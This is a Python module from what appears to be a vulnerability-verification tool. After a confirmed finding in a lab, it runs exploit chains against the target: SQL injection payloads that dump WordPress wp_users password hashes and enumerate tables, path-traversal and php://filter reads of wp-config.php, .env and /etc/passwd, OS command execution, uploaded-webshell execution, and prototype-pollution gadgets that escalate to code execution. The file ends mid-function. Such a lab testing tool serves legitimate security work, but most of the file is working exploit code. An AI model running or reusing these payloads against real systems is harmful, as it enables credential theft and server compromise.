"""
Post-verification weaponization: extends confirmed trigger to full impact.
Inspired by binchomp's Phase 03 Weaponize — reusable exploit chain libraries per vuln_class.

After dynamic_verify confirms a vulnerability, run_weaponization() reuses the same Docker lab
session (boot) to demonstrate full impact before teardown: dump wp_users, read wp-config.php,
run OS commands, execute uploaded webshell, etc.

SECURITY: Only runs against ephemeral Docker labs created by binoracle.
          Never called against real production targets.
"""

import re
from typing import Optional, Callable, TYPE_CHECKING

if TYPE_CHECKING:
    import requests

__all__ = ["run_weaponization", "weaponization_is_hard_proof", "WEAPONIZATION_WEAK_CONFIDENCE"]

_TIMEOUT = 20  # seconds per weaponization HTTP request


def _step(step_fn: Optional[Callable], msg: str) -> None:
    if step_fn is not None:
        try:
            step_fn(f"[weaponize] {msg}")
        except Exception:
            pass


def _infer_vuln_class(res) -> str:
    """Infer the vulnerability class from WpVerifyResult evidence."""
    tecnica = (res.evidence.get("tecnica") or "").lower()
    vuln_class = (res.evidence.get("vuln_class") or "").lower()
    # SQLi techniques
    if any(x in tecnica for x in ("error-based", "union", "boolean", "time-based", "sqli",
                                   "order-by-context")):
        return "sqli"
    # LFI / path traversal
    if any(x in tecnica for x in ("canary", "traversal", "lfi", "path")):
        return "lfi"
    # SSTI — check before generic RCE so template engines get specialized chain
    if any(x in tecnica for x in ("ssti", "template-inject", "jinja", "twig", "smarty",
                                   "pebble", "freemarker")) or any(x in vuln_class for x in
                                   ("ssti", "template-inject", "server-side-template")):
        return "ssti"
    # SSRF
    if any(x in tecnica for x in ("ssrf", "server-side-request")) or any(x in vuln_class for x in
                                   ("ssrf", "server-side-request")):
        return "ssrf"
    # Prototype pollution
    if any(x in tecnica for x in ("prototype", "proto-pollut", "pp-")) or any(x in vuln_class for x in
                                   ("prototype-pollution", "proto-pollut")):
        return "prototype_pollution"
    # JWT bypass
    if any(x in tecnica for x in ("jwt", "token-bypass", "alg:none", "weak-secret")) or any(
            x in vuln_class for x in ("jwt", "jwt-bypass", "jwt-weakness")):
        return "jwt_bypass"
    # Command injection / RCE
    if any(x in tecnica for x in ("command", "rce", "exec", "shell", "code-injection")):
        return "rce"
    # XSS — stored or reflected
    if any(x in tecnica for x in ("xss", "cross-site-scripting", "stored-xss", "reflected-xss")) or any(
            x in vuln_class for x in ("xss", "cross-site-scripting", "stored-xss", "reflected-xss")):
        return "xss"
    # Confirm-string based (generic)
    if tecnica in ("confirm-string", "password-reset"):
        return ""
    # Auth bypass
    if any(x in tecnica for x in ("bypass", "auth", "header-bypass")):
        return "auth_bypass"
    # File upload
    if "upload" in tecnica:
        return "arbitrary_file_upload"
    # XXE
    if any(x in tecnica for x in ("xxe", "xml-external", "dtd")) or any(
            x in vuln_class for x in ("xxe", "xml-external")):
        return "xxe"
    # NoSQL injection
    if any(x in tecnica for x in ("nosql", "mongo", "operator-inject")) or any(
            x in vuln_class for x in ("nosql", "nosql-injection")):
        return "nosql"
    # Zip-slip / archive extraction
    if any(x in tecnica for x in ("zip-slip", "zip_slip", "archive-extract", "traversal-zip")) or any(
            x in vuln_class for x in ("zip-slip", "zip_slip", "arbitrary-file-write")):
        return "zip_slip"
    # EL injection (SpEL, Thymeleaf, Jinja2 — escalate to RCE via template)
    if any(x in tecnica for x in ("el-inject", "spel", "expression-lang", "thymeleaf")) or any(
            x in vuln_class for x in ("el-injection", "expression-language", "spring-spel")):
        return "el_injection"
    # Mass assignment — check if admin fields were accepted
    if any(x in tecnica for x in ("mass-assign", "over-posting")) or any(
            x in vuln_class for x in ("mass-assignment", "mass-assign", "parameter-binding")):
        return "mass_assignment"
    # Race condition — double-redemption proof
    if any(x in tecnica for x in ("race-condition", "double-redemption", "toctou")) or any(
            x in vuln_class for x in ("race-condition", "race-cond")):
        return "race_condition"
    # HTTP request smuggling — differential proof
    if any(x in tecnica for x in ("smuggling", "desync", "cl.te", "te.cl")) or any(
            x in vuln_class for x in ("http-request-smuggling", "request-smuggling")):
        return "http_smuggling"
    # Werkzeug/Flask debug console
    if any(x in tecnica for x in ("werkzeug", "flask-debug", "debug-console")) or any(
            x in vuln_class for x in ("werkzeug-debug", "flask-debug", "debug-rce")):
        return "werkzeug_debug"
    # CORS misconfiguration
    if any(x in tecnica for x in ("cors", "cross-origin", "acao")) or any(
            x in vuln_class for x in ("cors-misconfiguration", "cors", "cross-origin-resource")):
        return "cors"
    # Information disclosure
    if any(x in tecnica for x in ("info-disclose", "data-leak", "secret-exposure")) or any(
            x in vuln_class for x in ("information-disclosure", "info-disclosure",
                                       "data-exposure", "secret-exposure")):
        return "info_disclosure"
    # JWT algorithm confusion (broken-auth broader class)
    if any(x in vuln_class for x in ("broken-auth", "jwt-confusion", "algo-confusion")):
        return "jwt_confusion"
    return ""


def _send(boot, method: str, endpoint: str, params: Optional[dict] = None,
          data: Optional[dict] = None, headers: Optional[dict] = None,
          session=None) -> "Optional[requests.Response]":
    """Send a request via the boot session, return response or None.

    Type annotation note: was 'Optional[object]' despite always returning a real
    requests.Response at runtime (or None) -- that loose annotation is the single root cause
    of ~50 mypy attr-defined noise entries across this file's ~15 call sites, each accessing
    .status_code/.text on what mypy saw as a bare 'object'. All verified correct at runtime
    (every call site already null-checks before use); this is a type-only fix, no behavior
    change -- kept lazy via TYPE_CHECKING so this stays import-safe even if requests were ever
    made optional."""
    try:
        sess = session or (boot.sub_sess if hasattr(boot, "sub_sess") and boot.sub_sess else None)
        if sess is None:
            import requests as _req
            sess = _req.Session()
        url = boot.base_url.rstrip("/") + "/" + endpoint.lstrip("/")
        meth = (method or "GET").upper()
        r = sess.request(
            meth, url,
            params=params if meth == "GET" else None,
            data=data if meth != "GET" else None,
            json=None,
            headers=headers or {},
            timeout=_TIMEOUT,
            allow_redirects=True,
        )
        return r
    except Exception:
        return None


def _weaponize_sqli(boot, res, step_fn) -> dict:
    """Dump wp_users via SQLi after confirmed verification."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    param = (ev.get("sqli_param") or ev.get("parametro_ganador") or ev.get("param") or "")
    method = ev.get("metodo") or ev.get("method") or "GET"
    base_params = {k: v for k, v in ev.items()
                   if k not in ("sqli_param", "parametro_ganador", "payload_ganador",
                                "tecnica", "endpoint", "metodo", "method") and isinstance(v, str)}
    # Remove internal keys
    base_params = {k: v for k, v in base_params.items()
                   if not k.startswith("_") and not k.startswith("mysql") and not k.startswith("canal")}

    if not endpoint or not param:
        return {"technique": "sqli_dump", "data": {}, "impact": "",
                "error": "missing endpoint or param in evidence"}

    _step(step_fn, f"attempting wp_users dump via SQLi (endpoint={endpoint}, param={param})")
    found_users = []

    # --- Strategy 1: Error-based extraction ---
    error_payload = (
        "1' AND extractvalue(1,concat(0x7e,"
        "(SELECT concat(user_login,0x3a,user_pass) FROM wp_users LIMIT 1)))-- -"
    )
    p1 = dict(base_params)
    p1[param] = error_payload
    r1 = _send(boot, method, endpoint, params=p1 if method.upper() == "GET" else None,
               data=p1 if method.upper() != "GET" else None)
    if r1 and r1.status_code == 200:
        body = r1.text or ""
        # WP hash pattern: $P$BXXXXXXXX or $P$HXXXXXXXX
        matches = re.findall(r'~([^<"&\s]+:\$P\$[^\s<"&]+)', body)
        for m in matches:
            if ":" in m:
                login, pw_hash = m.split(":", 1)
                found_users.append({"user_login": login.strip("~"), "user_pass": pw_hash})
        # Also look for version-only exfil (may come back as ~5.7.x:...)
        if not found_users:
            # Try to extract any visible hash
            hash_matches = re.findall(r'\$P\$[A-Za-z0-9./]{20,}', body)
            login_matches = re.findall(r'~([a-zA-Z0-9_.\-@]+):\$P\$', body)
            for i, h in enumerate(hash_matches[:3]):
                login = login_matches[i] if i < len(login_matches) else f"user_{i}"
                found_users.append({"user_login": login, "user_pass": h})

    # --- Strategy 2: UNION-based dump (try column counts 2-8) ---
    if not found_users:
        _step(step_fn, "error-based extraction empty, trying UNION SELECT dump")
        for col_count in range(2, 9):
            # Try user_login in position 1 and user_pass in position 2
            for login_pos in range(1, col_count):
                for pass_pos in range(1, col_count):
                    if login_pos == pass_pos:
                        continue
                    cols = ["NULL"] * col_count
                    cols[login_pos - 1] = "user_login"
                    cols[pass_pos - 1] = "user_pass"
                    union_payload = (
                        f"' UNION SELECT {','.join(cols)} FROM wp_users-- -"
                    )
                    p2 = dict(base_params)
                    p2[param] = union_payload
                    r2 = _send(boot, method, endpoint,
                               params=p2 if method.upper() == "GET" else None,
                               data=p2 if method.upper() != "GET" else None)
                    if r2 and r2.status_code == 200:
                        body2 = r2.text or ""
                        hash_matches = re.findall(r'\$P\$[A-Za-z0-9./]{20,}', body2)
                        if hash_matches:
                            # Try to find associated logins
                            login_candidates = re.findall(
                                r'(?:admin|user|editor|author|contributor|[a-z][a-z0-9_]{2,19})',
                                body2[:2000])
                            for i, h in enumerate(hash_matches[:5]):
                                login = login_candidates[i] if i < len(login_candidates) else f"user_{i}"
                                found_users.append({"user_login": login, "user_pass": h})
                            break
                if found_users:
                    break
            if found_users:
                break

    if found_users:
        _step(step_fn, f"wp_users dump SUCCESS: {len(found_users)} credential(s) extracted")
        # Enrich: DB name + table list via UNION SELECT on information_schema
        _db_meta: dict = {}
        try:
            for _cc in range(2, 7):
                _cols = ["NULL"] * _cc
                _cols[0] = "database()"
                _ep_db = dict(base_params)
                _ep_db[param] = f"' UNION SELECT {','.join(_cols)}-- -"
                _rd = _send(boot, method, endpoint,
                            params=_ep_db if method.upper() == "GET" else None,
                            data=_ep_db if method.upper() != "GET" else None)
                if _rd and _rd.status_code == 200:
                    _db_m = re.search(r'\b([a-z0-9_]{2,40})\b', _rd.text or "", re.IGNORECASE)
                    if _db_m and _db_m.group(1) not in ("null", "NULL", "1", "0"):
                        _db_meta["database"] = _db_m.group(1)
                        break
            # Table enumeration from information_schema
            for _cc in range(2, 7):
                _cols = ["NULL"] * _cc
                _cols[0] = "table_name"
                _ep_tbl = dict(base_params)
                _ep_tbl[param] = (
                    f"' UNION SELECT {','.join(_cols)} FROM information_schema.tables "
                    f"WHERE table_schema=database() LIMIT 5-- -"
                )
                _rt = _send(boot, method, endpoint,
                            params=_ep_tbl if method.upper() == "GET" else None,
                            data=_ep_tbl if method.upper() != "GET" else None)
                if _rt and _rt.status_code == 200:
                    _tbl_names = re.findall(r'\b(wp_[a-z_]+|[a-z][a-z0-9_]{3,30})\b',
                                            _rt.text or "")
                    _uniq_tbls = list(dict.fromkeys(
                        t for t in _tbl_names
                        if t not in ("null", "NULL", "table", "schema", "name")))[:8]
                    if _uniq_tbls:
                        _db_meta["tables"] = _uniq_tbls
                        break
        except Exception:
            pass
        return {
            "technique": "sqli_dump",
            "data": {"wp_users": found_users[:5], "db_enumeration": _db_meta},
            "db_enumeration": _db_meta,
            "user_hashes": [u.get("user_pass", "") for u in found_users[:3]],
            "impact": (f"Admin credentials exfiltrated: "
                       f"{', '.join(u['user_login'] for u in found_users[:3])} — "
                       f"hash type: {'phpass ($P$)' if any('$P$' in u.get('user_pass','') for u in found_users) else 'unknown'}"
                       + (f" | DB: {_db_meta.get('database','')} tables: {_db_meta.get('tables',[])[:4]}"
                          if _db_meta else "")),
        }
    # --- Strategy 3: Generic user table dump (non-WP targets) ---
    # Enumerate user-like tables via information_schema, then dump email/password columns
    _step(step_fn, "wp_users not found — trying generic table enumeration via information_schema")
    generic_users = []
    _GENERIC_TABLES = ["users", "accounts", "auth_user", "admin", "members", "customers",
                       "user_accounts", "site_users", "auth_users"]
    # First try to get version/DB type
    for _enum_table in _GENERIC_TABLES:
        for col_count in range(2, 7):
            cols = ["NULL"] * col_count
            # Try email in col 1, password/hash in col 2 (most common layout)
            cols[0] = "email"
            cols[1] = "password"
            _ep = dict(base_params)
            _ep[param] = f"' UNION SELECT {','.join(cols)} FROM {_enum_table}-- -"
            _ru = _send(boot, method, endpoint,
                        params=_ep if method.upper() == "GET" else None,
                        data=_ep if method.upper() != "GET" else None)
            if _ru and _ru.status_code == 200:
                _body_u = _ru.text or ""
                # Match email:password-like patterns
                _pairs = re.findall(r'([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-z]{2,})', _body_u)
                if _pairs:
                    # Look for hash alongside each email
                    _hashes = re.findall(r'(?:\$2[aby]\$|\$argon|\$sha|\$1\$|\$6\$|[0-9a-f]{32,64})',
                                         _body_u)
                    for _i, _email in enumerate(_pairs[:5]):
                        _pw = _hashes[_i] if _i < len(_hashes) else "?"
                        generic_users.append({"email": _email, "password_hash": _pw,
                                              "table": _enum_table})
                    break
        if generic_users:
            break

    if generic_users:
        _step(step_fn, f"generic user dump SUCCESS: {len(generic_users)} record(s)")
        return {
            "technique": "sqli_dump_generic",
            "data": {"users": generic_users[:5]},
            "impact": (f"User credentials exfiltrated from '{generic_users[0]['table']}': "
                       f"{', '.join(u['email'] for u in generic_users[:3])}"),
        }
    _step(step_fn, "sqli dump: no credentials extracted (wp_users + generic tables empty)")
    return {
        "technique": "sqli_dump",
        "data": {},
        "impact": "",
        "error": "dump attempted but no credentials appeared in responses",
    }


def _weaponize_lfi(boot, res, step_fn) -> dict:
    """Read wp-config.php via LFI after confirmed path traversal."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    param = ev.get("path_param") or ev.get("parametro_ganador") or ev.get("param") or ""
    method = ev.get("metodo") or ev.get("method") or "GET"
    # Try multiple traversal depths for wp-config.php
    # In a standard Docker WP install: ABSPATH = /var/www/html/
    # wp-config.php is at /var/www/html/wp-config.php
    _step(step_fn, f"attempting wp-config.php read via LFI (endpoint={endpoint}, param={param})")

    traversal_targets = [
        "../../wp-config.php",
        "../../../wp-config.php",
        "../../../../wp-config.php",
        "../../../../../wp-config.php",
        "../../../../../../wp-config.php",
        "../../../../../../../wp-config.php",
        "../../../../../../../../wp-config.php",
        # Absolute paths in some verifiers
        "/var/www/html/wp-config.php",
    ]

    db_credentials = {}
    auth_keys = ""

    for path_payload in traversal_targets:
        p = {param: path_payload}
        r = _send(boot, method, endpoint,
                  params=p if method.upper() == "GET" else None,
                  data=p if method.upper() != "GET" else None)
        if r is None or r.status_code != 200:
            continue
        body = r.text or ""
        # Check if wp-config.php content appeared
        if "DB_NAME" in body or "DB_PASSWORD" in body or "table_prefix" in body:
            # Extract credentials
            for key in ("DB_NAME", "DB_USER", "DB_PASSWORD", "DB_HOST", "table_prefix",
                        "AUTH_KEY", "SECURE_AUTH_KEY", "LOGGED_IN_KEY"):
                m = re.search(rf"define\s*\(\s*['\"]?{key}['\"]?\s*,\s*['\"]([^'\"]+)['\"]",
                               body, re.IGNORECASE)
                if m:
                    if key in ("AUTH_KEY", "SECURE_AUTH_KEY", "LOGGED_IN_KEY"):
                        auth_keys += f"{key}={m.group(1)[:20]}... "
                    else:
                        db_credentials[key] = m.group(1)
            _step(step_fn, f"wp-config.php read SUCCESS at depth={path_payload!r}")
            break

    if db_credentials:
        return {
            "technique": "lfi_config",
            "data": {
                "db_credentials": db_credentials,
                "auth_keys": auth_keys.strip(),
                "traversal_path": path_payload,
            },
            "impact": (f"wp-config.php exfiltrated: DB_USER={db_credentials.get('DB_USER','?')}, "
                       f"DB_PASSWORD={'***' if db_credentials.get('DB_PASSWORD') else 'not found'}, "
                       f"table_prefix={db_credentials.get('table_prefix','wp_')}"),
            "file_read_success": True,
            "db_credentials_extracted": {k.lower(): v for k, v in db_credentials.items()},
        }

    # --- PHP wrapper escalation ---
    # Traversal may be blocked by sanitizers that strip ../ but allow PHP wrappers.
    _step(step_fn, "trying PHP wrappers for LFI escalation (php://filter, php://input)")
    _php_wrapper_targets = [
        ("php://filter/convert.base64-encode/resource=wp-config.php", "wp-config.php"),
        ("php://filter/convert.base64-encode/resource=../../wp-config.php", "wp-config.php"),
        ("php://filter/convert.base64-encode/resource=/var/www/html/wp-config.php", "wp-config.php"),
        ("php://filter/read=convert.base64-encode/resource=wp-config.php", "wp-config.php"),
        ("php://filter/convert.base64-encode/resource=.env", ".env"),
        ("php://filter/convert.base64-encode/resource=../../.env", ".env"),
    ]
    import base64 as _b64
    for _wrapper_payload, _target_name in _php_wrapper_targets:
        _p = {param: _wrapper_payload}
        _r = _send(boot, method, endpoint,
                   params=_p if method.upper() == "GET" else None,
                   data=_p if method.upper() != "GET" else None)
        if _r is None or _r.status_code != 200:
            continue
        _body = _r.text or ""
        # Look for base64-encoded content (long run of base64 chars)
        _b64_match = re.search(r'([A-Za-z0-9+/]{60,}={0,2})', _body)
        if not _b64_match:
            continue
        try:
            _decoded = _b64.b64decode(_b64_match.group(1) + "==").decode("utf-8", errors="replace")
        except Exception:
            continue
        if "DB_NAME" in _decoded or "DB_PASSWORD" in _decoded or "table_prefix" in _decoded:
            # Extracted wp-config.php via PHP wrapper
            _php_creds = {}
            for key in ("DB_NAME", "DB_USER", "DB_PASSWORD", "DB_HOST", "table_prefix"):
                _m = re.search(rf"define\s*\(\s*['\"]?{key}['\"]?\s*,\s*['\"]([^'\"]+)['\"]",
                               _decoded, re.IGNORECASE)
                if _m:
                    _php_creds[key] = _m.group(1)
            _step(step_fn, f"PHP wrapper LFI SUCCESS via {_wrapper_payload[:60]!r}")
            return {
                "technique": "lfi_php_wrapper",
                "data": {
                    "wrapper_payload": _wrapper_payload,
                    "db_credentials": _php_creds,
                    "decoded_snippet": _decoded[:300],
                },
                "impact": (f"wp-config.php exfiltrated via PHP wrapper: "
                           f"DB_USER={_php_creds.get('DB_USER','?')}, "
                           f"table_prefix={_php_creds.get('table_prefix','wp_')}"),
                "file_read_success": True,
                "db_credentials_extracted": {k.lower(): v for k, v in _php_creds.items()},
            }
        elif "DATABASE_URL" in _decoded or "SECRET_KEY" in _decoded or "JWT_SECRET" in _decoded:
            _step(step_fn, f"PHP wrapper LFI SUCCESS (.env) via {_wrapper_payload[:60]!r}")
            return {
                "technique": "lfi_php_wrapper",
                "data": {
                    "wrapper_payload": _wrapper_payload,
                    "decoded_snippet": _decoded[:300],
                },
                "impact": "Sensitive config file (.env) read via PHP wrapper — credentials present",
                "file_read_success": True,
            }

    # --- Generic config file fallback (non-WP targets) ---
    _step(step_fn, "wp-config.php not found — trying generic app config files")
    _GENERIC_CONFIGS = [
        # .env files (Node/Ghost/Strapi/Django/etc)
        (".env", re.compile(r'(DATABASE_URL|DB_PASSWORD|SECRET_KEY|JWT_SECRET|'
                            r'MAIL_PASSWORD|REDIS_URL|S3_SECRET)\s*=\s*(\S+)', re.I)),
        ("../../.env", re.compile(r'(DATABASE_URL|DB_PASSWORD|SECRET_KEY|JWT_SECRET)\s*=\s*(\S+)', re.I)),
        ("../../../.env", re.compile(r'(DATABASE_URL|SECRET_KEY|JWT_SECRET)\s*=\s*(\S+)', re.I)),
        # Ghost content/data/config
        ("config.production.json", re.compile(r'"(url|database|mail|password)"\s*:', re.I)),
        ("../../config.production.json", re.compile(r'"(database|password)"\s*:', re.I)),
        # Strapi
        ("config/database.js", re.compile(r'(password|username|database)\s*:', re.I)),
        # etc/passwd fallback
        ("/etc/passwd", re.compile(r'root:x:0:0')),
        ("../../../../../../etc/passwd", re.compile(r'root:x:0:0')),
    ]
    for _cfg_path, _pattern in _GENERIC_CONFIGS:
        _p = {param: _cfg_path}
        _r = _send(boot, method, endpoint,
                   params=_p if method.upper() == "GET" else None,
                   data=_p if method.upper() != "GET" else None)
        if _r is None or _r.status_code != 200:
            continue
        _body = _r.text or ""
        if _pattern.search(_body):
            _hits = _pattern.findall(_body)
            _extracted = {str(k): str(v)[:80] for k, v in (_hits[:5] if isinstance(_hits[0], tuple) else
                          [(h, "") for h in _hits[:5]])} if _hits else {}
            _step(step_fn, f"generic config read SUCCESS: {_cfg_path}")
            return {
                "technique": "lfi_generic_config",
                "data": {"file": _cfg_path, "extracted_keys": _extracted,
                         "body_snippet": _body[:500]},
                "impact": (f"Sensitive config file '{_cfg_path}' readable: "
                           f"{', '.join(list(_extracted.keys())[:3]) if _extracted else 'credentials present'}"),
            }

    # --- phar:// probe: best-effort check for PHP phar deserialization surface ---
    # phar:// can trigger PHP object deserialization if the app reads user-supplied paths.
    # We probe a benign phar path; a non-404/500 response indicates PHP processes it,
    # which is a signal worth flagging for manual follow-up.
    if endpoint and param:
        try:
            _phar_payload = "phar:///tmp/binoracle_test.phar/test.txt"
            _pp = {param: _phar_payload}
            _rp = _send(boot, method, endpoint,
                        params=_pp if method.upper() == "GET" else None,
                        data=_pp if method.upper() != "GET" else None)
            if _rp is not None and _rp.status_code not in (400, 404, 500):
                _step(step_fn, f"phar:// probe → HTTP {_rp.status_code} (not blocked — potential deserialization surface)")
                return {
                    "technique": "lfi_phar_surface",
                    "data": {"phar_payload": _phar_payload,
                             "response_code": _rp.status_code,
                             "body_snippet": (_rp.text or "")[:200]},
                    "phar_tested": True,
                    "impact": (f"phar:// not blocked (HTTP {_rp.status_code}) — "
                               f"potential PHP object deserialization surface via LFI"),
                }
        except Exception:
            pass

    _step(step_fn, "LFI weaponization: no sensitive config extracted")
    return {
        "technique": "lfi_config",
        "data": {},
        "impact": "",
        "error": "LFI traversal successful but no sensitive config content extracted",
    }


def _weaponize_rce(boot, res, step_fn) -> dict:
    """Run OS fingerprinting commands via confirmed RCE."""
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    param = ev.get("cmd_param") or ev.get("parametro_ganador") or ev.get("param") or ""
    method = ev.get("metodo") or ev.get("method") or "GET"
    # Build the fingerprint command
    fingerprint_cmd = "id; hostname; uname -a; cat /etc/passwd | head -3; ls /var/www/html/ | head -5"

    _step(step_fn, f"attempting RCE fingerprint (endpoint={endpoint}, param={param})")

    if not endpoint or not param:
        # Try to run via admin panel as fallback
        return {"technique": "rce_fingerprint", "data": {}, "impact": "",
                "error": "missing endpoint or param in evidence"}

    # Try the winning payload structure but replace with fingerprint command
    winning_payload = ev.get("payload_ganador") or ev.get("payload") or ""

    # Heuristic: replace the original command in the payload with our fingerprint
    # Common patterns: &cmd=id, ?c=id, ?exec=id, etc.
    test_payloads = [fingerprint_cmd]
    if winning_payload:
        # Try to substitute just the command part
        for placeholder in ["id", "whoami", "echo test"]:
            if placeholder in winning_payload:
                test_payloads.insert(0, winning_payload.replace(placeholder, fingerprint_cmd))

    output_data = {}
    for payload in test_payloads:
        p = {param: payload}
        r = _send(boot, method, endpoint,
                  params=p if method.upper() == "GET" else None,
                  data=p if method.upper() != "GET" else None)
        if r is None:
            continue
        body = r.text or ""
        # Look for command output signals
        uid_match = re.search(r'uid=\d+\(([^\)]+)\)', body)
        hostname_match = re.search(r'(?:^|\n)([a-z0-9][-a-z0-9]{0,62})\n', body, re.MULTILINE)
        uname_match = re.search(r'Linux\s+\S+\s+\S+\s+#', body)
        if uid_match or uname_match:
            output_data["user"] = uid_match.group(1) if uid_match else "www-data"
            output_data["hostname"] = hostname_match.group(1) if hostname_match else "unknown"
            output_data["uname"] = uname_match.group(0)[:80] if uname_match else ""
            output_data["raw_output"] = body[:500]
            _step(step_fn, f"RCE fingerprint SUCCESS: user={output_data['user']}")
            break

    if output_data:
        # Build structured os_fingerprint dict from individual commands
        _os_fp: dict = {}
        _raw = output_data.get("raw_output", "")
        if output_data.get("user"):
            _os_fp["user"] = output_data["user"]
        if output_data.get("uname"):
            _os_fp["uname"] = output_data["uname"]
        if output_data.get("hostname"):
            _os_fp["hostname"] = output_data["hostname"]
        # Try to extract /etc/passwd first line (root:x:0:0:...)
        _passwd_m = re.search(r'(root:[^:\n]+:[^:\n]+:[^:\n]+:[^:\n]+:[^:\n]+:[^\n]+)', _raw)
        if _passwd_m:
            _os_fp["passwd_root"] = _passwd_m.group(1)[:120]
        # Try to extract distro from os-release output
        _distro_m = re.search(r'PRETTY_NAME="([^"]+)"', _raw)
        if _distro_m:
            _os_fp["distro"] = _distro_m.group(1)
        # Try to extract webroot file listing
        _ls_m = re.findall(r'(wp-(?:config|content|includes|admin)[^\s<"&]*)', _raw)
        if _ls_m:
            _os_fp["webroot_files"] = list(dict.fromkeys(_ls_m))[:5]
        output_data["os_fingerprint"] = _os_fp
        return {
            "technique": "rce_fingerprint",
            "data": output_data,
            "os_fingerprint": _os_fp,
            "rce_command_output": _raw[:500],
            "impact": (f"OS command execution confirmed as {output_data.get('user','www-data')} "
                       f"on host {output_data.get('hostname','unknown')}"
                       + (f" ({_os_fp['distro']})" if _os_fp.get('distro') else "")),
        }
    _step(step_fn, "RCE fingerprint: command output not parseable from response")
    return {
        "technique": "rce_fingerprint",
        "data": {},
        "impact": "",
        "error": "RCE verified but fingerprint command output not detected in response",
    }


def _weaponize_file_upload(boot, res, step_fn) -> dict:
    """Execute confirmed uploaded webshell."""
    ev = res.evidence
    uploaded_path = (ev.get("uploaded_path") or ev.get("upload_url") or
                     ev.get("webshell_url") or "")
    _step(step_fn, f"attempting webshell execution (path={uploaded_path!r})")

    if not uploaded_path:
        return {"technique": "webshell_exec", "data": {}, "impact": "",
                "error": "no uploaded_path in evidence"}

    # Execute the webshell with a fingerprint command
    r = _send(boot, "GET", uploaded_path.replace(boot.base_url, ""),
              params={"c": "id; hostname; uname -a"})
    if r and r.status_code == 200:
        body = r.text or ""
        uid_match = re.search(r'uid=\d+\(([^\)]+)\)', body)
        if uid_match:
            _step(step_fn, f"webshell execution SUCCESS: user={uid_match.group(1)}")
            return {
                "technique": "webshell_exec",
                "data": {"output": body[:500], "user": uid_match.group(1)},
                "impact": f"RCE via uploaded webshell as {uid_match.group(1)}",
            }

    return {"technique": "webshell_exec", "data": {}, "impact": "",
            "error": "webshell found but output not parsed"}


def _weaponize_auth_bypass(boot, res, step_fn) -> dict:
    """Verify admin access via confirmed auth bypass."""
    _step(step_fn, "probing admin-only endpoints via auth bypass credentials")

    # Try admin REST API with bypass credentials or no auth
    admin_endpoints = [
        ("/wp-json/wp/v2/users?context=edit", "GET"),
        ("/wp-admin/users.php", "GET"),
        ("/wp-json/wp/v2/users", "GET"),
    ]

    users_found = 0
    for ep, m in admin_endpoints:
        r = _send(boot, m, ep, session=boot.admin_sess if hasattr(boot, "admin_sess") else None)
        if r and r.status_code == 200:
            body = r.text or ""
            # Count user objects
            user_logins = re.findall(r'"user_login"\s*:\s*"([^"]+)"', body)
            admin_logins = re.findall(r'"slug"\s*:\s*"([^"]+)"', body)
            count = len(user_logins) or len(admin_logins)
            if count > 0:
                users_found = count
                _step(step_fn, f"admin endpoint {ep} returned {count} user(s)")
                break

    if users_found:
        return {
            "technique": "admin_access",
            "data": {"users_found": users_found},
            "impact": f"Admin panel accessible — {users_found} user(s) enumerated",
        }
    return {"technique": "admin_access", "data": {}, "impact": "",
            "error": "auth bypass verified but admin endpoints returned no user data"}


def _weaponize_prototype_pollution(boot, res, step_fn) -> dict:
    """Escalate confirmed prototype pollution to RCE via Node.js child_process gadget.

    After Object.prototype is polluted, inject shell:true + env into the prototype
    so any subsequent spawn/exec call in the app becomes a shell command.
    Then trigger an endpoint that internally calls spawn/exec.
    """
    ev = res.evidence
    endpoint = ev.get("endpoint") or ev.get("ep", "")
    poll_endpoint = ev.get("poll_endpoint") or "/api/status"
    method = ev.get("metodo") or ev.get("method") or "POST"
    pp_tech = ev.get("pp_technique") or "__proto__"

    _step(step_fn, f"PP post-exploit: escalating to child_process RCE via {pp_tech!r}")

    if not endpoint:
        return {"technique": "pp_rce", "data": {}, "impact": "",
                "error": "missing endpoint in evidence"}

    import json as _json

    rce_token = re.sub(r'[^a-zA-Z0-9]', '', str(id(step_fn)))[:8] + "ppRCE"

    # Strategy 1: Pollute shell:true so any spawn() becomes a shell command
    # Then trigger an endpoint that calls spawn/exec internally
    shell_pollution_payloads = [
        # __proto__ with shell:true + env injection
        {"__proto__": {"shell": True, "env": {"PP_RCE": rce_token}}},
        # constructor.prototype path
        {"constructor": {"prototype": {"shell": True, "env": {"PP_RCE": rce_token}}}},
        # execArgv pollution (node --eval injection)
        {"__proto__": {"execArgv": [f"--eval=process.env.PP_RCE='{rce_token}'"]}},
        # argv0 pollution
        {"__proto__": {"argv0": f"echo {rce_token}"}},
    ]

    for shell_payload in shell_pollution_payloads:
        pl_json = _json.dumps(shell_payload)
        r1 = _send(boot, method, endpoint,
                   data=None, headers={"Content-Type": "application/json"},
                   session=getattr(boot, "sub_sess", None))
        if r1 is None:
            # Try direct HTTP request
            try:
                import requests as _rq
                _sess = _rq.Session()
                _url = boot.base_url.rstrip("/") + "/" + endpoint.lstrip("/")
                _r = _sess.request(method, _url, data=pl_json,
                                   headers={"Content-Type": "application/json"},
                                   timeout=_TIMEOUT)
                r1 = _r
            except Exception:
                continue

        # Poll for RCE confirmation
        r2 = _send(boot, "GET", poll_endpoint)
        if r2 and rce_token in (r2.text or ""):
            _step(step_fn, f"PP→RCE CONFIRMADO: token {rce_token!r} en {poll_endpoint}")
            return {
                "technique": "pp_rce",
                "data": {
                    "rce_token": rce_token,
                    "pollution_payload": str(shell_payload)[:200],
                    "poll_endpoint": poll_endpoint,
                },
                "impact": f"Prototype pollution escalated to RCE: token {rce_token!r} injected via shell:true gadget",
            }

    # Strategy 2: Check if PP can override toJSON/toString for XSS→data exfil
    _step(step_fn, "PP→RCE not confirmed; probing for data exfil via polluted methods")
    tojson_payload = {"__proto__": {"toJSON": f"function(){{return '{rce_token}';}}",
                                    "toString": f"function(){{return '{rce_token}';}}",
                                    "valueOf": rce_token}}
    _send(boot, method, endpoint,
          data=_json.dumps(tojson_payload).encode(),
          headers={"Content-Type": "application/json"})
    r4 = _send(boot, "GET", poll_endpoint)
    if r4 and rce_token in (r4.text or ""):
        return {
            "technique": "pp_method_override",
            "data": {"rce_token": rce_token},
            "impact": "Prototype pollution overrides toJSON/toString — data exfil via serialization",
        }

    return {
        "technique": "pp_rce",
        "data": {},
        "impact": "",
        "error": "PP escalation attempted but RCE token not found in poll endpoint",
    }


def _weaponize_jwt(boot, res, step_fn) -> dict:
